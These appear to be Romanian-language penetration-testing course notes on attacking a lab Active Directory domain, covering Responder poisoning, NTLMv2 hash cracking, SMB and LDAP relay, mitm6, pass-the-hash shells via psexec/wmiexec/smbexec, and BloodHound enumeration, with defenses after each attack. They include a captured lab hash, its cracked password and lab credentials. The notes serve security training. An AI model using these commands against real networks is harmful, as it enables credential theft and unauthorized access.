# Attacking Active Directory: Initial Attack Vectors:
## Initial AD Attack Vectors:
### LLMNR Poisoning Overview:
`LLMR `                         - Protocol de rezolvare a numelor folosit când DNS nu răspunde; vulnerabil la spoofing și folosit de Responder pentru a captura hash-uri NTLM.

`LLMR Poisoning`                - Atac în care atacatorul răspunde fals la cererile LLMNR din rețea, făcând o stație să se autentifice către el; astfel capturează hash-uri NTLM care pot fi apoi crăckate sau folosite pentru relay.

`NBT-NS`                        - Mecanism vechi de rezolvare a numelor (NetBIOS Name Service); poate fi ușor falsificat pentru a redirecționa traficul către un atacator și pentru a captura autentificări.


`WPAD`                          - Protocol pentru descoperirea automată a configurării proxy; poate fi exploatat dacă nu este configurat corect, permițând atacatorului să furnizeze un proxy malițios și să intercepteze traficul.

Vrei să continui și cu:

```bash
sudo responder -I tun0 -dwP
```
Dupa ce primim hash-ul o sa avem posibilitatea dea face brut la hash cu `hashcat` sau `john`:
```bash
hashcat -m 5600 hashes.txt rockyou.txt
```

Memul cu LLMR Poisoning:
![README-2025-11-20-13-12-02.png](../../../src/img/README-2025-11-20-13-12-02.png)


Attacul dat lucreaza in forma urmatoare:

![README-2025-11-20-11-05-47.png](../../../src/img/README-2025-11-20-11-05-47.png) 


### Capturing Hashes with Responder:

```bash
responder -I eth0 -dwv
```
Dupa aceasta utilizatorul aceseasa resursa gresita de genu `\\<IP_responder>` si primim hash-ul acestuia

```
[*] [DHCP] Found DHCP server IP: 172.16.49.254, now waiting for incoming requests...
[*] [NBT-NS] Poisoned answer sent to 172.16.49.145 for name MARVEL (service: Domain Master Browser)
[*] [NBT-NS] Poisoned answer sent to 172.16.49.145 for name MARVEL (service: Domain Master Browser)
[*] [NBT-NS] Poisoned answer sent to 172.16.49.145 for name MARVEL (service: Domain Master Browser)
[*] [NBT-NS] Poisoned answer sent to 172.16.49.145 for name MARVEL (service: Browser Election)
[SMB] NTLMv2-SSP Client   : 172.16.49.145
[SMB] NTLMv2-SSP Username : MARVEL\fcastle
[SMB] NTLMv2-SSP Hash     : fcastle::MARVEL:68e9075bfd1a2253:1711F02FB7EEC04D0D1C79D77E75C4DD:010100000000000080C81BF93958DC01BCF43009E325FB3F00000000020008004D0034004F00330001001E00570049004E002D004E00460044003500580049005A00540048003600540004003400570049004E002D004E00460044003500580049005A0054004800360054002E004D0034004F0033002E004C004F00430041004C00030014004D0034004F0033002E004C004F00430041004C00050014004D0034004F0033002E004C004F00430041004C000700080080C81BF93958DC0106000400020000000800500050000000000000000100000000200000C8B8E417918D95A60079B84E45599682D06AD2ABD1BC3305E86DD55534C20515BF57E9B0E29ADEE6245AFDAB1992C94561BD476AC88355299BB27C88B7580F890A001000000000000000000000000000000000000900240063006900660073002F003100370032002E00310036002E00340039002E003100340033000000000000000000
```

###  Cracking Our Captured Hashes:
```bash
hashcat -m 5600 hash.fcastle all.txt
```
Rezultatul trebuie sa arata in felul urmator:
```bash
FCASTLE::MARVEL:68e9075bfd1a2253:1711f02fb7eec04d0d1c79d77e75c4dd:010100000000000080c81bf93958dc01bcf43009e325fb3f00000000020008004d0034004f00330001001e00570049004e002d004e00460044003500580049005a00540048003600540004003400570049004e002d004e00460044003500580049005a0054004800360054002e004d0034004f0033002e004c004f00430041004c00030014004d0034004f0033002e004c004f00430041004c00050014004d0034004f0033002e004c004f00430041004c000700080080c81bf93958dc0106000400020000000800500050000000000000000100000000200000c8b8e417918d95a60079b84e45599682d06ad2abd1bc3305e86dd55534c20515bf57e9b0e29adee6245afdab1992c94561bd476ac88355299bb27c88b7580f890a001000000000000000000000000000000000000900240063006900660073002f003100370032002e00310036002e00340039002e003100340033000000000000000000:Password123456789
```

### LLMNR Poisoning Mitigation:

#### Cea mai eficientă metodă de protecție este dezactivarea LLMNR și NBT-NS.
Cum dezactivezi LLMNR:
În Group Policy, mergi la:

Local Computer Policy → Computer Configuration → Administrative Templates → Network → DNS Client și activezi opțiunea „Turn OFF Multicast Name Resolution”.

Cum dezactivezi NBT-NS:

Deschizi setările plăcii de rețea:

Network Connections → Proprietățile adaptorului → TCP/IPv4 → Advanced → WINS și selectezi „Disable NetBIOS over TCP/IP”.

Dacă organizația nu poate renunța la LLMNR / NBT-NS, atunci se recomandă:

Network Access Control (NAC):

Pentru a controla ce dispozitive au voie să se conecteze în rețea.

Parole puternice:

Parole lungi (ideal peste 14 caractere), complexe și care evită termeni comuni.Cu cât parola este mai solidă, cu atât este mai greu pentru un atacator să spargă hash-ul capturat.

Mitigarea atacurilor de tip LLMNR (Link-Local Multicast Name Resolution) și NBT-NS (NetBIOS Name Service)
 **Cea mai bună apărare este dezactivarea LLMNR și NBT-NS:**
1. **Dezactivarea LLMNR:**
    - Accesează:
        - _Local Computer Policy_ > _Computer Configuration_ > _Administrative Templates_ > _Network_ > _DNS Client_.
    - Selectează opțiunea: **"Turn OFF Multicast Name Resolution"**.
2. **Dezactivarea NBT-NS:**
    - Accesează:
        - _Network Connections_ > _Network Adapter Properties_ > _TCP/IPv4 Properties_ > _Advanced tab_ > _WINS tab_.
    - Selectează opțiunea: **"Disable NetBIOS over TCP/IP"**.
![README-2025-11-18-13-53-05.png](../../../src/img/README-2025-11-18-13-53-05.png)


Aceștea sunt pași care trebuie urmați pentru a micșora riscul acestui atac.


### SMB Relay Attacks:
`SMB`                           - Protocol de partajare a fișierelor și imprimantelor în rețele Windows; poate fi abuzat pentru atacuri precum SMB Relay dacă SMB signing nu este activat.

`SMB Relay`                     - În loc să spargem (crack-uim) hash-urile capturate cu Responder, putem redirecționa (relay) aceste hash-uri către anumite sisteme din rețea și, în unele cazuri, putem obține acces direct fără a cunoaște parola.

Requirements:
- SMB signing trebuie să fie dezactivat sau să nu fie impus (not enforced) pe țintă.
- Credentialele reluate (relayed user credentials) trebuie să fie de administrator pe mașina țintă pentru a avea valoare reală (pentru a putea executa acțiuni privilegiate).

Pentru a starta acest tip de attack trebuie sa configuram fisierul `nano /usr/share/responder/Responder.conf`

![README-2025-11-18-14-15-42.png](../../../src/img/README-2025-11-18-14-15-42.png)
Suntem interesati in 2 setari:
```
SMB = Off
HTTP = Off
```

Identify Hosts without SMB Signing:
```bash
nmap --script=smb2-security-mode.nse -p445 10.0.0.0/24
```
![README-2025-11-18-14-15-04.png](../../../src/img/README-2025-11-18-14-15-04.png)

Cu scripturile la `nmap` putem depista hosturile care nu semneaza `smb` si sa le scriem intrun fisier ca `target.txt`:

Instalam srcipturile `impacket-*`:
```bash
sudo apt install impacket-scripts
```

```bash
impacket-ntlmrelayx -tf target.txt -smb2support
impacket-ntlmrelayx -tf target.txt -smb2support -i # to get shell we can use -i si pe urma nc -lvnp <portul_care_este_returnat_de_ntlmrelayx>
impacket-ntlmrelayx -tf target.txt -smb2support -c "whoami" # rulam de odata comanda dorita  
```
### SMB Relay Attacks Defenses:
1. Activează SMB Signing pe toate dispozitivele
- Pro: Blochează complet atacul
- Contra: Poate cauza probleme de performanță la transferurile de fișiere

2. Dezactivează autentificarea NTLM în rețea
- Pro: Blochează complet atacul
- Contra: Dacă Kerberos încetează să funcționeze, Windows revine automat la NTLM

3. Account tiering (separarea nivelurilor de conturi)

- Pro: Limitează accesul administratorilor de domeniu doar la anumite task-uri
(ex.: se loghează doar pe serverele care chiar necesită privilegii DA)
- Contra: Poate fi dificil de implementat și aplicat consecvent
 
4. Restricționarea administratorilor locali

- Pro: Poate preveni o mare parte din mișcarea laterală
- Contra: Poate crește numărul de tichete / probleme raportate la service desk

### Gaining Shell Access:
Sunt multe metode de-a primi un shell pe host o sa discutam despre `msfconsole` shell in cazul acesta:

Folosim modulul din msfconsole `windows/smb/psexec` setam optiunele pentru RHOST si altele pe urma `exploit`:
![README-2025-11-21-09-35-37.png](../../../src/img/README-2025-11-21-09-35-37.png)
Pentru a primi un shell pe hosturile noastre putem sa folosim si utilita `psexec.py` in felul urmator:
```bash
psexec.py marvel.local/fcastle:'Password1'@<IP_addresa>
```
![README-2025-11-21-09-38-27.png](../../../src/img/README-2025-11-21-09-38-27.png)

In utilitele date avem posibilitatea sa folosim nu doar `passwordul` dar putem sa folosim de odata si `hash`-ul pentru a ne loga si a primi un shell:
```bash
psexec.py administrator@<IP> -hashes LM:NT
```
![README-2025-11-21-09-41-13.png](../../../src/img/README-2025-11-21-09-41-13.png)

In modulele de `msfconsole` la fel avem posibilitatea sa folosim un hash in loc de parola directa:

![README-2025-11-20-15-31-15.png](../../../src/img/README-2025-11-20-15-31-15.png)

Mai avem un tool pentru a primi un shell pe host:
```bash
wmiexec.py administrator@<IP> -hashes LM:NT 
```

![README-2025-11-20-15-34-10.png](../../../src/img/README-2025-11-20-15-34-10.png)

Toolul dat la fel este pentru a generea un shell pe host `smbexec.py`:
```bash
smbexec.py administrator@<IP> -hashes LM:NT
```
![README-2025-11-20-15-34-36.png](../../../src/img/README-2025-11-20-15-34-36.png)
```bash

```

###  IPv6 Attacks Overview:
`LDAP Relay`        - Atac în care atacatorul folosește autentificarea NTLM primită de la o victimă și o retransmite (relay) către un server LDAP/LDAPS din Active Directory. Dacă signing nu este impus, atacatorul poate modifica atribute AD (ex. adăugare utilizatori la grupuri, schimbarea parolelor, delegări).

`Mitm6`             - Instrument de atac care exploatează preferința Windows pentru IPv6. Atacatorul creează un server IPv6 fals (rogue DHCPv6/DNS) și redirecționează traficul victimei. În combinație cu NTLM Relay, poate trimite autentificarea victimei către DC și obține acces privilegiat.


### IPv6 DNS Takeover via mitm6:
Install `mitm6`:
```bash
sudo pip2 install mitm6
# sau 
sudo apt install mitm6
```
Rularea tipului de attack relay:
```bash
impacket-ntlmrelayx -6 -t ldaps://172.16.49.144 -wh fakewpad.marve.local -l lootme 
...

[*] Protocol Client DCSYNC loaded..
[*] Protocol Client IMAPS loaded..
[*] Protocol Client IMAP loaded..
[*] Protocol Client MSSQL loaded..
[*] Protocol Client SMTP loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Protocol Client SMB loaded..
[*] Protocol Client RPC loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Running in relay mode to single host
[*] Setting up SMB Server on port 445
[*] Setting up HTTP Server on port 80
[*] Setting up WCF Server on port 9389
[*] Setting up RAW Server on port 6666
[*] Multirelay disabled

[*] Servers started, waiting for connections
...
```

Rulam si attackul de mitm pentru a prinde hash-urile:
```bash
sudo mitm6 -d marvel.local
...
Starting mitm6 using the following configuration:
Primary adapter: eth0 [00:0c:29:46:c7:6a]
IPv4 address: 172.16.49.143
IPv6 address: fe80::75a2:c2dd:e312:bfa3
DNS local search domain: marvel.local
DNS allowlist: marvel.local
IPv6 address fe80::9991:1 is now assigned to mac=00:0c:29:5f:12:82 host=HYDRA-DC.MARVEL.local. ipv4=
IPv6 address fe80::9991:2 is now assigned to mac=00:0c:29:03:5f:85 host=SPIDERMAN.MARVEL.local. ipv4=
...
```
Dupa ce sunt setate toolurile date este nevoie sa facem un reboot la unul din useri. Dupa asta o sa putem vedea ceva de genul dat:
![README-2025-11-20-16-36-41.png](../../../src/img/README-2025-11-20-16-36-41.png)

`ntlmrelay` trebuie sa ne returneze ceva de genul dat:
![README-2025-11-20-16-47-59.png](../../../src/img/README-2025-11-20-16-47-59.png)

![README-2025-11-20-16-44-21.png](../../../src/img/README-2025-11-20-16-44-21.png)
Ideiea consta in aceea ca daca nu a fost nici o logare este posibil sa avem un account de honeypot 

### IPv6 Attack Defenses:
1. Blochează traficul IPv6 abuzat de mitm6 (dacă nu folosești IPv6 intern)

        Atacurile de tip IPv6 poisoning (ex: mitm6) profită de faptul că Windows face automat interogări IPv6 chiar și în rețele doar IPv4.
        Dacă organizația nu folosește IPv6, cea mai sigură metodă este:

        🔹 Blochează în firewall (prin GPO) următoarele tipuri de trafic:

            Inbound → DHCPv6
            Core Networking – Dynamic Host Configuration Protocol for IPv6 (DHCPv6-In)
            Inbound → Router Advertisement
            Core Networking – Router Advertisement (ICMPv6-In)
            Outbound → DHCPv6
            Core Networking – Dynamic Host Configuration Protocol for IPv6 (DHCPv6-Out)

Acest lucru previne atacatorul să se prezinte ca DNS/DHCPv6 fals (ce face mitm6).

Dezactivarea completă a IPv6 poate crea efecte nedorite, de aceea blocarea traficului recomandat este preferată.

2. Dezactivează WPAD dacă nu este folosit

        Dacă organizația nu folosește WPAD:
        dezactivează-l prin Group Policy
        dezactivează serviciul WinHttpAutoProxySvc
        Asta previne atacuri în care un server WPAD fals redirecționează traficul victimei.

3. Blochează LDAP Relay

        Relay-ul către LDAP/LDAPS poate fi prevenit DOAR prin:
        activarea LDAP Signing
        activarea LDAP Channel Binding
        Fără aceste două setări → DC-ul poate accepta NTLM Relay.

4. Protejează conturile sensibile

        Pune utilizatorii administrativi în Protected Users
        SAU
        marchează conturile ca „Account is sensitive and cannot be delegated”

Asta previne impersonarea lor prin relay/delegare abuzivă.

### Passback Attacks:
A Pen Tester’s Guide to Printer Hacking - https://www.mindpointgroup.com/blog/how-to-hack-through-a-pass-back-attack/

### Initial Internal Attack Strategy:
1. Begin the day with mitm6 or Responder

Start by running mitm6 or Responder to catch NTLM traffic early.
These tools work best when users start logging in and generating network activity.

2. Run scans to generate traffic

Perform network scans (Nmap, Masscan, etc.) to stimulate additional traffic.
More traffic = more chances to capture credentials or relay authentication.

3. If scans take too long, look for websites in scope

If scanning is slow, enumerate websites or web services quickly using something like:

        http_version
        lightweight web scanners
        banner grabbing
        Web services often reveal easy entry points.

4. Look for default credentials on web logins

Always check internal admin panels or devices for factory-default credentials:

        Printers
        Jenkins
        Cameras
        Switches / Routers
        Web dashboards
        Anything with a login page
        These are common and often overlooked.

5. Think outside the box

Be creative.
Try unusual attack paths, forgotten systems, weird ports, abandoned applications — internal networks often have many misconfigurations.

![README-2025-11-21-10-16-18.png](../../../src/img/README-2025-11-21-10-16-18.png)

## Attacking Active Directory: Post-Compromise Enumeration:
There are a few tools that offer quick and efficient enumeration:

        BloodHound
        PlumHound
        ldapdomaindump
        PingCastle
        And whatever else your heart desires
### Domain Enumeration with ldapdomaindump:

ldapdomaindump este un instrument folosit pentru:

        enumerarea obiectelor Active Directory
        extragerea informațiilor publice sau semi-publice din LDAP
        generarea unor rapoarte HTML/JSON cu toată structura domeniului

Nu exploatează nimic — folosește interogări LDAP legitime, exact cum o fac utilitarele Windows.
```bash
sudo ldapdomaindump ldaps://172.16.49.145 -u 'MARVEL\fcastle' -p Password1
```

### Domain Enumeration with Bloodhound:
Install bloodhound:
```bash
pip isntall bloodhound
#sau prin apt
sudo apt intall bloodhound
``` 
Rulam `neo4j` pentru baza de date:
```bash
sudo neo4j console
```
Dupa ce rulam o sa vedem o adresa locala unde trebuie sa ne logam:
```bash
#Credintialele by defoult
neo4j
neo4j #This was change in axis-mambo-sheriff-smart-couple-8019
```
Pe urma rulam singur `bloodhound`:
```bash
sudo bloodhound 
```
In cazul meu a fost necesar sa schimb si fisierul de configuratie:
```bash
sudo nano /etc/bhapi/bhapi.json #Aici schimbam credintialele
```
Credintialele pentru `bloodhound`:
```bash
admin
jR\GmSGB3=QVHr0w
```
Pentru a colecta datele ca ulterior acestea sa fie vizuabele rulam un colector:
```bash
sudo bloodhound-python -d MARVEL.local -u pparker -p Password1 -ns 172.16.49.144 -c all 
...
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: marvel.local
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (hydra-dc.marvel.local:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: hydra-dc.marvel.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 3 computers
INFO: Connecting to LDAP server: hydra-dc.marvel.local
INFO: Found 8 users
INFO: Found 52 groups
INFO: Found 3 gpos
INFO: Found 2 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: SPIDERMAN.MARVEL.local
INFO: Querying computer: THEPANISHER.MARVEL.local
INFO: Querying computer: HYDRA-DC.MARVEL.local
INFO: Done in 00M 01S
```

### Domain enumeration with Plumhound:
[PlumHound](https://github.com/PlumHound/PlumHound) 
```bash
#install guide & use
git clone https://github.com/PlumHound/PlumHound
sudo pip3 install --break-system-packages  -r requirements.txt
#run plumhound
sudo python3 PlumHound.py --easy -p axis-mambo-sheriff-smart-couple-8019 
```
![README-2025-12-01-13-39-56.png](../../../src/img/README-2025-12-01-13-39-56.png)
```bash
sudo python3 PlumHound.py -x tasks/default.tasks -p "axis-mambo-sheriff-smart-couple-8019"
```
Dupa scanarea data o sa avem tot in fisierul `index.html` 
```bash
firefox index.html #si putem vede informatiea despre retea noastra
```

### Domain Enumeration with PingCastle:
[PingCastle](https://www.pingcastle.com/)
Un tool pentru reteau de domain controler si tot cei legat de accesta este instalat pe windows.
